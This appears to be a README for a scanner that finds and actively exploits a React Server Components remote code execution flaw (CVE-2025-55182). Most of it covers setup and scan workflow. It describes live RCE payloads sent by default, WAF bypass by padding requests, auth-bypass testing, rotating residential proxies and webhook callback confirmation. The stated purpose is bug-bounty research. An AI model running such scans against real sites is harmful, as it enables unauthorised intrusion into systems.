# React2Shell Scanner

**Version:** v2.27.1 | **Updated:** December 2025

Comprehensive scanner for CVE-2025-55182 (React Server Components RCE). Includes active RCE payload testing, OS fingerprinting, WAF bypass, callback verification, automatic NVD CVE correlation, and proxy IP tracking.

## 📖 Getting Started

**What is this?** A security scanner that finds React Server Components RCE vulnerabilities (CVE-2025-55182) in web applications.

**What do I need?**
- A Linux VPS (Ubuntu/Debian)
- A proxy service account ([Webshare.io](https://proxy.webshare.io/))
- 15-30 minutes for setup

**How long does setup take?**
- **First-time setup:** 15-30 minutes (12 steps)
- **Running a scan:** 10 minutes to several hours (depends on number of targets)

**Where do I start?**
1. Read [Prerequisites](#prerequisites) - Make sure you have what you need
2. Follow [Installation & Setup](#installation--setup) - Complete 12-step setup guide
3. Try [Quick Start](#quick-start---your-first-scan) - Run your first scan

**Need help?** Check [Troubleshooting](#troubleshooting) or [Command Reference](#command-reference).

## Table of Contents

1. [Features](#features)
2. [Prerequisites](#prerequisites)
3. [Installation & Setup](#installation--setup)
4. [Quick Start](#quick-start---your-first-scan)
5. [Running Scans](#running-scans)
6. [Understanding Scan Modes](#understanding-scan-modes)
7. [Advanced Features](#advanced-features)
8. [Results & Reporting](#results--reporting)
9. [Troubleshooting](#troubleshooting)
10. [Command Reference](#command-reference)
11. [References](#references)

---

## 🚀 Quick Navigation

**New to React2Shell?** Follow these sections in order:

1. **[Prerequisites](#prerequisites)** - Gather what you need (VPS, proxy account, etc.)
2. **[Installation & Setup](#installation--setup)** - Complete 12-step setup guide (15-30 minutes)
3. **[Quick Start](#quick-start---your-first-scan)** - Run your first scan (10 steps)

**Already set up?** Jump to:

- **[Running Scans](#running-scans)** - Complete scan workflow
- **[Scan Options](#scan-options)** - Customize your scans (safe mode, callbacks, etc.)
- **[Command Reference](#command-reference)** - All available commands
- **[Troubleshooting](#troubleshooting)** - Common issues and solutions

**Quick Commands Reference:**

```bash
# First time setup
cd ~/React2Shell
source venv/bin/activate
export PROXY="http://username:password@p.webshare.io:80"

# Run a scan
screen -S scan-session
cd ~/React2Shell && source venv/bin/activate
./scripts/fast_scan.sh domains.txt my-scan

# Check results
cd my-scan-scan/
cat my-scan_results.json | jq '.[] | select(.rce_confirmed == true)'
```

---

## Features

- 🔥 **Aggressive RCE Payload Testing** - Multiple payload variants (Assetnote, lachlan2k POCs, PowerShell)
- 🎯 **OS Fingerprinting** - Auto-detects Windows/Linux, uses appropriate payloads
- 🛡️ **WAF Bypass** - 128KB junk data prepending to evade inspection
- ⚡ **Stop-on-RCE** - Scanning stops immediately when RCE confirmed
- 🔔 **Callback Verification** - Webhook support for definitive proof
- 📊 **NVD CVE Correlation** - Automatic search for related CVEs in National Vulnerability Database
- 📝 **Reproduction Steps** - Full instructions with manual verification process for bug bounty programs
- 🔍 **Subdomain Discovery** - Integrated subfinder and httpx for attack surface mapping
- 🌐 **Proxy IP Tracking** - Captures exit node IP used for each vulnerability detection
- 🤖 **AI-Enhanced Reports** - Optional Claude AI integration for professional bug bounty reports with impact analysis

---

## Prerequisites

**Checklist - Gather these before starting:**

- [ ] **Linux VPS** (Ubuntu/Debian recommended) - You need SSH access
- [ ] **Proxy service account** - [Webshare.io](https://proxy.webshare.io/) recommended (REQUIRED)
- [ ] **Optional:** NVD API key - [Request here](https://nvd.nist.gov/developers/request-an-api-key) (for enhanced CVE correlation)
- [ ] **Optional:** Webhook.site URL - [Get one here](https://webhook.site) (for RCE verification)
- [ ] **Optional:** Anthropic API key - [Get here](https://console.anthropic.com/) (for AI-enhanced reports)

**What you'll need:**
- SSH access to your VPS
- Your proxy username and password from Webshare.io
- Basic command-line knowledge (copy/paste commands is fine)

---

## Installation & Setup

**📋 Complete VPS setup guide - follow each step in order. Don't skip steps!**

---

### ✅ Step 1: Connect to Your VPS

**What to do:**
1. Open your terminal/SSH client
2. Connect to your VPS using SSH

```bash
# Replace 'your-vps-ip' with your actual VPS IP address
ssh root@your-vps-ip

# OR if you're using a non-root user:
ssh username@your-vps-ip
```

**✅ What you should see:**
```
Welcome to Ubuntu 22.04 LTS
root@vps:~#
```

**⚠️ Troubleshooting:**
- If connection fails, check your VPS IP and SSH key
- Make sure your VPS is running and accessible

---

### ✅ Step 2: Update System Packages

**What to do:**
Run these commands to update your system packages.

```bash
# Update package list
sudo apt update

# Upgrade existing packages (this may take a few minutes)
sudo apt upgrade -y
```

**✅ What you should see:**
```
Reading package lists... Done
Building dependency tree... Done
...
0 upgraded, 0 newly installed, 0 to remove
```

**⏱️ Expected time:** 2-5 minutes

### ✅ Step 3: Install Python and Basic Tools

**What to do:**
Install Python and git (needed for the project).

```bash
# Install Python 3.8+ and pip
sudo apt install python3 python3-pip python3-venv -y

# Verify Python installation
python3 --version
```

**✅ What you should see:**
```
Python 3.10.12
```
(or Python 3.8 or higher)

```bash
# Install git (needed to clone repository)
sudo apt install git -y

# Verify git installation
git --version
```

**✅ What you should see:**
```
git version 2.34.1
```

**⚠️ If you see errors:** Make sure Step 2 completed successfully.

---

### ✅ Step 4: Install Go Programming Language

**What to do:**
Install Go (needed for subfinder and httpx tools).

```bash
# Remove any existing Go installation (if any)
sudo rm -rf /usr/local/go

# Download Go 1.24.11 (latest stable)
cd /tmp
wget https://go.dev/dl/go1.24.11.linux-amd64.tar.gz

# Extract Go to /usr/local
sudo tar -C /usr/local -xzf go1.24.11.linux-amd64.tar.gz

# Clean up downloaded file
rm go1.24.11.linux-amd64.tar.gz

# Add Go to PATH (permanent - so it works after reboot)
echo 'export PATH=$PATH:/usr/local/go/bin:~/go/bin' >> ~/.bashrc

# Reload shell configuration
source ~/.bashrc

# Verify Go installation
go version
```

**✅ What you should see:**
```
go version go1.24.11 linux/amd64
```

**⚠️ If you see "command not found":**
- Make sure you ran `source ~/.bashrc`
- Try opening a new terminal/SSH session
- Verify the file was extracted: `ls /usr/local/go/bin/go`

**⏱️ Expected time:** 1-2 minutes

### ✅ Step 5: Install Go Tools (subfinder and httpx)

**What to do:**
Install the subdomain discovery tools (subfinder and httpx).

```bash
# Install subfinder (subdomain enumeration tool)
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest

# Install httpx (HTTP probing and tech detection)
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest
```

**⏱️ This may take 2-5 minutes - be patient!**

```bash
# Verify tools are installed
subfinder -version
httpx -version
```

**✅ What you should see:**
```
v2.6.7
v1.3.7
```
(or similar version numbers)

**⚠️ If you see "command not found":**
- Make sure Go is in your PATH: `echo $PATH | grep go`
- Try: `~/go/bin/subfinder -version` (tools install to ~/go/bin)
- If that works, add to PATH: `echo 'export PATH=$PATH:~/go/bin' >> ~/.bashrc && source ~/.bashrc`

---

### ✅ Step 6: Install Additional Utilities

**What to do:**
Install jq (for JSON parsing) and screen (for keeping scans running).

```bash
# Install jq (JSON processor - needed for parsing scan results)
sudo apt install jq -y

# Install screen (keeps scans running after SSH disconnect)
sudo apt install screen -y

# Verify installations
jq --version
screen -v
```

**✅ What you should see:**
```
jq-1.6
Screen version 4.09.00
```
(or similar)

---

### ✅ Step 7: Clone React2Shell Repository

**What to do:**
Download the React2Shell project to your VPS.

```bash
# Navigate to home directory
cd ~

# Clone the repository
git clone https://github.com/apskis/React2Shell.git

# Enter the project directory
cd React2Shell

# Verify you're in the right place
pwd
```

**✅ What you should see:**
```
/root/React2Shell
```
(or `/home/username/React2Shell` if using a non-root user)

**✅ Verify files are there:**
```bash
ls -la
```

**✅ What you should see:**
```
README.md
requirements.txt
src/
scripts/
...
```

---

### ✅ Step 8: Create Python Virtual Environment

**What to do:**
Create an isolated Python environment for the project.

```bash
# Make sure you're in the React2Shell directory
cd ~/React2Shell

# Create virtual environment (isolates Python dependencies)
python3 -m venv venv

# Activate virtual environment
source venv/bin/activate
```

**✅ What you should see:**
Your prompt should now show `(venv)` at the beginning:
```
(venv) root@vps:~/React2Shell#
```

**⚠️ Important:** You must activate the virtual environment every time you open a new terminal session:
```bash
cd ~/React2Shell
source venv/bin/activate
```

---

### ✅ Step 9: Install Python Dependencies

**What to do:**
Install the required Python packages.

```bash
# Make sure virtual environment is activated (you should see (venv) in prompt)
# If not, run: source venv/bin/activate

# Upgrade pip to latest version
pip install --upgrade pip

# Install project dependencies
pip install -r requirements.txt
```

**✅ What you should see:**
```
Collecting requests
...
Successfully installed requests urllib3 ...
```

**✅ Verify installation:**
```bash
pip list
```

**✅ What you should see:**
```
Package    Version
---------- -------
pip        ...
requests   ...
urllib3    ...
```

**⏱️ Expected time:** 1-2 minutes

---

### ✅ Step 10: Make Scripts Executable

**What to do:**
Make the shell scripts executable so you can run them.

```bash
# Make sure you're in the React2Shell directory
cd ~/React2Shell

# Make shell scripts executable
chmod +x scripts/*.sh

# Verify scripts are executable
ls -la scripts/
```

**✅ What you should see:**
The permissions should show `x` (executable):
```
-rwxr-xr-x 1 root root ... fast_scan.sh
-rwxr-xr-x 1 root root ... scan_program.sh
```

### ✅ Step 11: Configure Screen (Recommended for Long Scans)

**What to do:**
Configure screen to keep scans running after you disconnect from SSH. **Highly recommended!**

```bash
# Create screen configuration file
cat > ~/.screenrc << 'EOF'
# Enable scrollback buffer (useful for reviewing scan output)
defscrollback 10000

# Automatically detach on hangup (keeps session alive)
autodetach on

# Enable visual bell instead of beep
vbell off
EOF

# Verify configuration file was created
cat ~/.screenrc
```

**✅ What you should see:**
```
defscrollback 10000
autodetach on
vbell off
```

**📖 Screen Commands Reference (save this for later):**
```bash
# Start new screen session with a name
screen -S scan-session

# List all screen sessions
screen -ls

# Reattach to a session
screen -r scan-session

# Reattach even if attached elsewhere (force)
screen -dr scan-session

# Detach from current session: Press Ctrl+A, then press D
# (Hold Ctrl, press A, release, then press D)
```

**💡 Why use screen?**
- If your SSH connection drops, your scan keeps running
- You can disconnect and reconnect later to check progress
- Essential for long-running scans

### ✅ Step 12: Configure API Credentials

**📋 This step is REQUIRED - you cannot run scans without it!**

---

#### 🔴 Proxy Configuration (REQUIRED)

**Step 12a: Get Your Proxy Credentials**

1. Go to [Webshare.io](https://proxy.webshare.io/) and sign up (or log in if you have an account)
2. After logging in, go to **Dashboard** → **Proxy List** → **Rotating Residential**
3. Find your **username** and **password** (they should be visible on the dashboard)
4. **Copy both** - you'll need them in the next step

**Step 12b: Set Proxy Environment Variable**

**What to do:**
Replace `YOUR_USERNAME` and `YOUR_PASSWORD` with your actual credentials from Webshare.io.

```bash
# Replace YOUR_USERNAME and YOUR_PASSWORD with your actual credentials
export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"
```

**Example (don't copy this - use your own credentials):**
```bash
export PROXY="http://john_doe:abc123xyz@p.webshare.io:80"
```

**✅ Verify it's set:**
```bash
echo $PROXY
```

**✅ What you should see:**
```
http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80
```
(Your actual credentials will be visible - this is normal)

**Step 12c: Make Proxy Persistent (Survives Reboots)**

**What to do:**
Add the proxy to your `.bashrc` so it loads automatically every time you log in.

```bash
# Add to ~/.bashrc so it loads on every login
# Replace YOUR_USERNAME and YOUR_PASSWORD with your actual credentials
echo 'export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"' >> ~/.bashrc

# Reload configuration
source ~/.bashrc

# Verify it's still set
echo $PROXY
```

**✅ What you should see:**
```
http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80
```

**⚠️ Important Notes:**
- ❌ **Don't use `sudo`** when setting environment variables - it doesn't preserve them
- ✅ Replace `YOUR_USERNAME` and `YOUR_PASSWORD` with your **actual** Webshare.io credentials
- ✅ The proxy URL format must be exactly: `http://username:password@p.webshare.io:80`
- ✅ The `PROXY` environment variable has **highest priority** and will be used automatically

#### 🟡 NVD API Key (Optional - Recommended)

**What it does:**
Enables enhanced CVE correlation by searching the National Vulnerability Database for related vulnerabilities.

**Step 12d: Get NVD API Key (Optional)**

1. Go to [NVD API Key Request](https://nvd.nist.gov/developers/request-an-api-key)
2. Fill out the form (it's free)
3. Check your email for the API key
4. Copy the API key

**Step 12e: Set NVD API Key**

```bash
# Replace 'your-api-key-here' with your actual NVD API key
export NVD_API_KEY="your-api-key-here"

# Verify it's set
echo $NVD_API_KEY
```

**Make it persistent:**
```bash
# Add to ~/.bashrc
echo 'export NVD_API_KEY="your-api-key-here"' >> ~/.bashrc
source ~/.bashrc
```

**💡 How it works:**
- **With API key**: Live NVD API queries, faster (0.6s delay), includes CVSS scores and references
- **Without API key**: Uses local CVE database only, slower (6s delay)

**📊 What gets searched:**
- React version-specific CVEs (e.g., "React 19.0.0")
- Next.js version-specific CVEs (e.g., "Next.js 14.1.0")
- React Server Components vulnerabilities
- General React/Next.js security advisories

**✅ Results saved in:** `*_enriched.json` file with CVE details and severity ratings

#### 🟡 Callback URL (Optional - Recommended for RCE Verification)

**What it does:**
Provides definitive proof of RCE by receiving a callback when code execution succeeds.

**Step 12f: Get Callback URL (Optional but Recommended)**

1. Open [https://webhook.site](https://webhook.site) in your browser
2. You'll see a unique URL at the top (looks like: `https://webhook.site/abc123-def456-ghi789`)
3. **Copy the entire URL** - this is your callback URL
4. **Keep the browser tab open** - you'll monitor it during scans

**Step 12g: Set Callback URL**

```bash
# Replace 'YOUR-ID' with the unique ID from webhook.site
# Example: If your URL is https://webhook.site/abc123-def456, use:
export CALLBACK_URL="https://webhook.site/abc123-def456"

# Verify it's set
echo $CALLBACK_URL
```

**✅ What you should see:**
```
https://webhook.site/abc123-def456-ghi789
```

**Make it persistent:**
```bash
# Add to ~/.bashrc
echo 'export CALLBACK_URL="https://webhook.site/YOUR-ID"' >> ~/.bashrc
source ~/.bashrc

# Verify it's still set
echo $CALLBACK_URL
```

**🔍 What to Look For During Scans:**
- When RCE is successful, your webhook will receive: `GET /YOUR-ID?r=11111`
- The `r=11111` parameter proves the server executed: `$((41*271)) = 11111`
- This provides **definitive proof** of code execution for bug bounty reports
- You'll see the request appear in your webhook.site browser tab

#### 🟡 Anthropic API Key (Optional - AI-Enhanced Reports)

**What it does:**
Enables AI-enhanced bug bounty reports with professional formatting, impact analysis, and detailed reproduction steps.

**Step 12h: Get Anthropic API Key (Optional)**

1. Sign up at [Anthropic Console](https://console.anthropic.com/)
2. Go to **API Keys** → **Create Key**
3. Copy your API key (starts with `sk-ant-`)
4. **Note:** You may need to add credits to your account

**Step 12i: Set Anthropic API Key**

```bash
# Replace 'sk-ant-api03-your-key-here' with your actual API key
export ANTHROPIC_API_KEY="sk-ant-api03-your-key-here"

# Verify it's set
echo $ANTHROPIC_API_KEY
```

**Make it persistent:**
```bash
# Add to ~/.bashrc
echo 'export ANTHROPIC_API_KEY="sk-ant-api03-your-key-here"' >> ~/.bashrc
source ~/.bashrc
```

**Step 12j: Install AI Dependency**

```bash
# Make sure you're in React2Shell directory
cd ~/React2Shell

# Create virtual environment if it doesn't exist
python3 -m venv venv

# Activate virtual environment
source venv/bin/activate

# Verify: you should see (venv) in your prompt
# Example: (venv) root@vps:~/React2Shell#

# Install the AI dependency
pip install -e ".[ai]"
# OR just: pip install anthropic>=0.39.0
```

**✅ Verify installation:**
```bash
pip list | grep anthropic
```

**💡 How it works:**
- **With API key**: AI-enhanced reports with professional formatting, impact analysis, step-by-step reproduction
- **Without API key**: Static template reports (still comprehensive, just not AI-enhanced)

**📝 Usage (after scanning):**
```bash
# Generate AI-enhanced reports
python -m src.reporting.cli -i results.json -o reports/ --ai
```

---

### ✅ Installation Complete!

**🎉 Congratulations!** You've completed the installation. 

**Quick verification checklist:**
- [ ] Python 3.8+ installed (`python3 --version`)
- [ ] Go installed (`go version`)
- [ ] subfinder and httpx installed (`subfinder -version`, `httpx -version`)
- [ ] React2Shell cloned (`cd ~/React2Shell && ls`)
- [ ] Virtual environment created and activated (see `(venv)` in prompt)
- [ ] Dependencies installed (`pip list`)
- [ ] Scripts executable (`ls -la scripts/`)
- [ ] **PROXY environment variable set** (`echo $PROXY` - REQUIRED!)
- [ ] Optional: Callback URL set (`echo $CALLBACK_URL`)
- [ ] Optional: NVD API key set (`echo $NVD_API_KEY`)
- [ ] Optional: Anthropic API key set (`echo $ANTHROPIC_API_KEY`)

**➡️ Next:** Go to [Quick Start](#quick-start---your-first-scan) to run your first scan!

---

## Quick Start - Your First Scan

**🎯 Follow these steps exactly to run your first scan.**

**Prerequisites:** Make sure you completed [Installation & Setup](#installation--setup) first!

---

### ✅ Step 1: Start Screen Session (Recommended)

**What to do:**
Start a screen session so your scan keeps running if you disconnect.

```bash
# Start a named screen session
screen -S scan-session
```

**✅ What you should see:**
A blank screen (you're now in the screen session).

**💡 Tip:** If you get disconnected, your scan will keep running!

---

### ✅ Step 2: Navigate to Project Directory

**What to do:**
Go to the React2Shell directory.

```bash
# Go to React2Shell directory
cd ~/React2Shell

# Verify you're in the right place
pwd
```

**✅ What you should see:**
```
/root/React2Shell
```
(or `/home/username/React2Shell`)

---

### ✅ Step 3: Activate Virtual Environment

**What to do:**
Activate the Python virtual environment.

```bash
# Activate Python virtual environment
source venv/bin/activate
```

**✅ What you should see:**
Your prompt should show `(venv)` at the beginning:
```
(venv) root@vps:~/React2Shell#
```

**⚠️ If you don't see `(venv)`:**
- Make sure you're in the React2Shell directory
- Try: `cd ~/React2Shell && source venv/bin/activate`

---

### ✅ Step 4: Verify Environment Variables

**What to do:**
Check that your environment variables are set correctly.

```bash
# Check PROXY (REQUIRED - scan won't work without this!)
echo $PROXY
```

**✅ What you should see:**
```
http://username:password@p.webshare.io:80
```
(Your actual credentials)

**❌ If you see nothing or empty:**
- Go back to [Step 12](#-step-12-configure-api-credentials) and set your PROXY
- Run: `source ~/.bashrc` to reload your configuration

**Optional checks:**
```bash
# Check CALLBACK_URL (optional but recommended)
echo $CALLBACK_URL
# Should show: https://webhook.site/YOUR-ID (if you set it)

# Check NVD_API_KEY (optional)
echo $NVD_API_KEY
# Should show: your-api-key-here (if you set it)

# Check ANTHROPIC_API_KEY (optional)
echo $ANTHROPIC_API_KEY
# Should show: sk-ant-api03-your-key-here (if you set it)
```

---

### ✅ Step 5: Create Target File

**What to do:**
Create a file with the domains you want to scan (one per line).

**Option A: Single target**
```bash
# Replace 'target.com' with your actual target domain
echo "target.com" > domains.txt

# Verify the file
cat domains.txt
```

**Option B: Multiple targets**
```bash
# Create file with multiple targets
cat > domains.txt << EOF
target1.com
target2.com
target3.com
EOF

# Verify the file
cat domains.txt
```

**✅ What you should see:**
```
target.com
```
(or multiple domains, one per line)

**💡 Tip:** You can use any domain name - the scanner will discover subdomains automatically.

---

### ✅ Step 6: Run Your First Scan

**What to do:**
Run the scan script with your target file.

```bash
# Run the scan (replace 'my-scan' with your preferred name)
./scripts/fast_scan.sh domains.txt my-scan
```

**Example:**
```bash
./scripts/fast_scan.sh domains.txt google-ai
```

**✅ What you should see:**
The scan will start and show progress:
```
[1/5] Running subfinder...
[2/5] Running httpx...
[3/5] Scanning for vulnerabilities...
...
```

**⏱️ Expected time:**
- Small scan (1-10 domains): 10-30 minutes
- Medium scan (10-100 domains): 30 minutes - 2 hours
- Large scan (100+ domains): 2+ hours

**📋 What the scan does:**
1. **Subdomain discovery** (subfinder) - Finds all subdomains
2. **Tech detection** (httpx) - Detects React/Next.js sites
3. **Vulnerability scanning** - Tests for CVE-2025-55182
4. **CVE correlation** - Maps findings to known CVEs
5. **Report generation** - Creates bug bounty reports

**⚠️ Important:**
- The scan will create a folder: `my-scan-scan/` with all results
- If RCE is confirmed, you'll see a big banner: `[!!! RCE CONFIRMED !!!]`
- The scan stops immediately when RCE is confirmed (for that target)

---

### ✅ Step 7: Monitor the Scan

**What to do:**
Watch the output to see progress.

**What you'll see:**
```
[1/5] Subfinder → Discovering subdomains...
  Found 150 subdomains for target.com

[2/5] httpx → Detecting React/Next.js sites...
  Found 25 React sites

[3/5] Scanner → Testing for vulnerabilities...
  Testing https://target.com/_next/rsc...
  [!!! RCE CONFIRMED !!!] https://target.com
  ================================================================================
  ...
```

**🔍 What to look for:**
- Subdomain discovery progress
- React/Next.js detection results
- Vulnerability scanning progress
- **RCE confirmations** (if found - big banner!)
- CVE correlation results
- Report generation status

**💡 Tip:** Keep the screen session open to watch progress in real-time.

---

### ✅ Step 8: Detach from Screen (Keep Scan Running)

**What to do:**
Detach from screen so the scan keeps running even if you disconnect.

**Press these keys in order:**
1. Hold **Ctrl**
2. Press **A** (while holding Ctrl)
3. Release both keys
4. Press **D**

**✅ What you should see:**
```
[detached from scan-session]
```

**✅ The scan continues running in the background!**

**⚠️ Important:** 
- Don't press Ctrl+D (that closes the terminal)
- Use Ctrl+A, then D (two separate key presses)

---

### ✅ Step 9: Reattach to Screen (Check Progress)

**What to do:**
Reconnect to your screen session to check scan progress.

```bash
# List all screen sessions
screen -ls
```

**✅ What you should see:**
```
There is a screen on:
  12345.scan-session    (Detached)
```

```bash
# Reattach to your scan session
screen -r scan-session
```

**✅ What you should see:**
You'll see the current scan output - it's still running!

**💡 Tip:** You can detach and reattach as many times as you want.

---

### ✅ Step 10: Check Results

**What to do:**
After the scan completes, check the results.

```bash
# Navigate to results folder (replace 'my-scan' with your scan name)
cd my-scan-scan/

# List all result files
ls -la
```

**✅ What you should see:**
```
my-scan_subs.txt          # Discovered subdomains
my-scan_httpx.json        # Tech detection results
my-scan_react.txt         # React/Next.js endpoints
my-scan_results.json      # Main scan results
my-scan_cve_enriched.json # CVE-enriched results
my-scan_reports/          # Bug bounty reports folder
```

**View vulnerable targets:**
```bash
# View only RCE confirmed targets
cat my-scan_results.json | jq '.[] | select(.rce_confirmed == true)'
```

**View all results:**
```bash
# View all scan results
cat my-scan_results.json | jq '.'
```

**Check reports:**
```bash
# List bug bounty reports
ls -la my-scan_reports/

# View a report
cat my-scan_reports/*.md
```

---

### 🎉 Congratulations!

**Your first scan is complete!** 

**📁 Results location:** `my-scan-scan/` folder

**📝 Next steps:**
- Review results in the `my-scan-scan/` folder
- Check bug bounty reports in `my-scan-scan/my-scan_reports/`
- Learn about [Running Scans](#running-scans) for advanced options
- Read [Understanding Scan Modes](#understanding-scan-modes) to customize your scans

---

## Running Scans

**📋 Complete scan workflow - follow these steps for every scan.**

**Before Starting Checklist:**
- [ ] VPS is set up ([Installation & Setup](#installation--setup) completed)
- [ ] PROXY environment variable is set (`echo $PROXY` shows your proxy)
- [ ] Optional: CALLBACK_URL is set (`echo $CALLBACK_URL`)
- [ ] Optional: NVD_API_KEY is set (`echo $NVD_API_KEY`)

---

### 📝 Step-by-Step Scan Process

#### ✅ Step 1: Start Screen Session

**What to do:**
Start a screen session to keep your scan running if you disconnect.

```bash
# Start a named screen session
screen -S scan-session
```

**✅ What you should see:**
A blank screen (you're now in the screen session).

---

#### ✅ Step 2: Navigate to Project

**What to do:**
Go to the React2Shell directory.

```bash
# Go to React2Shell directory
cd ~/React2Shell

# Verify you're in the right place
pwd
```

**✅ What you should see:**
```
/root/React2Shell
```

---

#### ✅ Step 3: Activate Virtual Environment

**What to do:**
Activate the Python virtual environment.

```bash
# Activate Python virtual environment
source venv/bin/activate
```

**✅ What you should see:**
Your prompt should show `(venv)`:
```
(venv) root@vps:~/React2Shell#
```

---

#### ✅ Step 4: Verify Environment Variables

**What to do:**
Check that your environment variables are set.

```bash
# Check PROXY (REQUIRED)
echo $PROXY
```

**✅ What you should see:**
```
http://username:password@p.webshare.io:80
```

**❌ If empty:** Go back to [Step 12](#-step-12-configure-api-credentials) and set your PROXY.

**Optional checks:**
```bash
# Check CALLBACK_URL (optional)
echo $CALLBACK_URL
# Should show: https://webhook.site/YOUR-ID (if set)

# Check NVD_API_KEY (optional)
echo $NVD_API_KEY
# Should show: your-api-key-here (if set)
```

---

#### ✅ Step 5: Prepare Target File

**What to do:**
Create a file with target domains (one per line).

**Option A: Single target**
```bash
# Replace 'target.com' with your actual target
echo "target.com" > domains.txt

# Verify
cat domains.txt
```

**Option B: Multiple targets (using editor)**
```bash
# Open nano editor
nano domains.txt

# Add one domain per line:
# target1.com
# target2.com
# target3.com

# Save: Press Ctrl+X, then Y, then Enter
```

**Option C: Multiple targets (one command)**
```bash
# Create file with multiple targets
cat > domains.txt << EOF
target1.com
target2.com
target3.com
EOF

# Verify file contents
cat domains.txt
```

**✅ What you should see:**
```
target.com
```
(or multiple domains, one per line)

---

#### ✅ Step 6: Run the Scan

**What to do:**
Run the scan script with your target file.

```bash
# Basic scan command
# Replace 'program-name' with your preferred name
./scripts/fast_scan.sh domains.txt program-name
```

**Example:**
```bash
# Scan targets for "google-ai" program
./scripts/fast_scan.sh domains.txt google-ai
```

**✅ What happens:**
- Creates folder: `program-name-scan/` with all results
- Runs subdomain discovery
- Detects React/Next.js sites
- Scans for vulnerabilities
- Correlates CVEs
- Generates bug bounty reports

**⏱️ Expected time:** Depends on number of targets (see [Quick Start](#quick-start---your-first-scan) for timing estimates)

**📋 What Happens During Scan:**

1. **Subdomain Discovery** (subfinder)
   - Discovers subdomains for each target domain
   - Saves to: `program-name_subs.txt`

2. **Tech Detection** (httpx)
   - Probes discovered subdomains
   - Detects React/Next.js sites
   - Saves to: `program-name_httpx.json`

3. **Vulnerability Scanning** (React2Shell scanner)
   - Scans React/Next.js endpoints
   - Tests for CVE-2025-55182
   - Executes RCE payloads (if enabled)
   - Saves to: `program-name_results.json`

4. **CVE Correlation** (NVD database)
   - Correlates findings with known CVEs
   - Enriches results with CVE details
   - Saves to: `program-name_cve_enriched.json`

5. **Report Generation**
   - Generates bug bounty reports
   - Saves to: `program-name_reports/` folder

---

#### ✅ Step 7: Monitor Scan Progress

**What to do:**
Watch the output to see scan progress.

**What you'll see:**
```
[1/5] Subfinder → Subdomain enumeration
  Found 150 subdomains for target.com

[2/5] httpx → Tech detection
  Found 25 React sites

[3/5] Scanner → Vulnerability detection
  Testing https://target.com/_next/rsc...
  [!!! RCE CONFIRMED !!!] https://target.com
  ================================================================================
  ...

[4/5] CVE Correlate → CVE mapping
  Found 3 related CVEs

[5/5] Reports → Bug bounty report generation
  Generated 1 report(s)
```

**🔍 What to look for:**
- Subdomain discovery progress
- React/Next.js detection results
- **RCE confirmations** (big banner if found!)
- CVE correlation results
- Report generation status

---

#### ✅ Step 8: Detach from Screen (Keep Running)

**What to do:**
Detach from screen so the scan keeps running.

**Press these keys:**
1. Hold **Ctrl**
2. Press **A** (while holding Ctrl)
3. Release both keys
4. Press **D**

**✅ What you should see:**
```
[detached from scan-session]
```

**✅ The scan continues running in the background!**

---

#### ✅ Step 9: Reattach to Check Progress

**What to do:**
Reconnect to check scan progress.

```bash
# List screen sessions
screen -ls
```

**✅ What you should see:**
```
There is a screen on:
  12345.scan-session    (Detached)
```

```bash
# Reattach to scan session
screen -r scan-session
```

**✅ What you should see:**
Current scan output - it's still running!

---

#### ✅ Step 10: Check Results After Completion

**What to do:**
After the scan completes, check the results.

```bash
# Navigate to results folder (replace 'program-name' with your scan name)
cd program-name-scan/

# List all result files
ls -la
```

**✅ What you should see:**
```
program-name_subs.txt          # Discovered subdomains
program-name_httpx.json        # Tech detection results
program-name_react.txt         # React/Next.js endpoints
program-name_results.json      # Main scan results
program-name_cve_enriched.json # CVE-enriched results
program-name_reports/          # Bug bounty reports folder
```

**View vulnerable targets:**
```bash
# View only RCE confirmed targets
cat program-name_results.json | jq '.[] | select(.rce_confirmed == true)'
```

**View all results:**
```bash
# View all scan results
cat program-name_results.json | jq '.'
```

**View CVE summary:**
```bash
# View CVE-enriched results
cat program-name_cve_enriched.json | jq '.cve_summary'
```

**Check bug bounty reports:**
```bash
# List reports
ls -la program-name_reports/

# View a report
cat program-name_reports/*.md
```

### Scan Options

**Default behavior (aggressive mode - all enabled by default):**
- ✅ **RCE payload testing**: ENABLED (sends actual RCE payloads to confirm vulnerability)
- ✅ **WAF bypass attempts**: ENABLED (prepends junk data to bypass WAFs)
- ✅ **Auth bypass testing**: ENABLED (tests authentication bypass on protected endpoints)
- ✅ **CVE correlation**: ENABLED (correlates findings with NVD database)
- ✅ **Uses `CALLBACK_URL` env var** if set (for RCE verification via webhook)
- ✅ **Uses `PROXY` env var** if set (for proxy rotation) - **highest priority** (overrides command-line `--proxy` if both are set)
- ✅ **Uses `NVD_API_KEY` env var** if set (for enhanced CVE lookups)

**All aggressive features are ON by default** - the scanner will actively test for RCE vulnerabilities. Use `--safe-mode` to disable all active testing.

**Safe mode** (indicator-only, no RCE execution):
```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**With explicit callback URL** (overrides env var if set):
```bash
./fast_scan.sh domains.txt program-name --callback "https://webhook.site/YOUR-ID"
```

**Disable specific features:**
```bash
# Disable RCE payload testing only (keep other aggressive features)
./fast_scan.sh domains.txt program-name --no-payload-test

# Disable WAF bypass only
./fast_scan.sh domains.txt program-name --no-waf-bypass

# Disable CVE correlation
./fast_scan.sh domains.txt program-name --no-correlate
```

**Re-scanning with cached results** (skip expensive discovery):

**Use `./fast_scan.sh --use-react` or `./fast_scan.sh --use-subs` for re-scans** - these options work with the shell scripts, not the direct scanner.

The scanner saves intermediate results from each scan stage. You can re-scan using these cached files to:
- **Save time**: Skip expensive subdomain enumeration and tech detection
- **Test different scan modes**: Re-run with different RCE payload options without re-discovering targets
- **Update results**: Re-scan after targets update their React versions or configurations
- **Debug issues**: Re-test specific targets after fixing scanner bugs or adding new payloads

**What gets cached:**
- `{program}_subs.txt` - Discovered subdomains from subfinder
- `{program}_httpx.json` - Tech detection results (React/Next.js sites)
- `{program}_react.txt` - Filtered React/Next.js endpoints ready for scanning

**Option 1: `--use-react` (Skip subfinder + httpx)**

This is the **fastest re-scan option**. It skips both subdomain enumeration and tech detection, using the cached React endpoints file directly.

**What it does:**
1. ✅ **Skips**: Subfinder subdomain enumeration (Step 1)
2. ✅ **Skips**: httpx tech detection (Step 2)
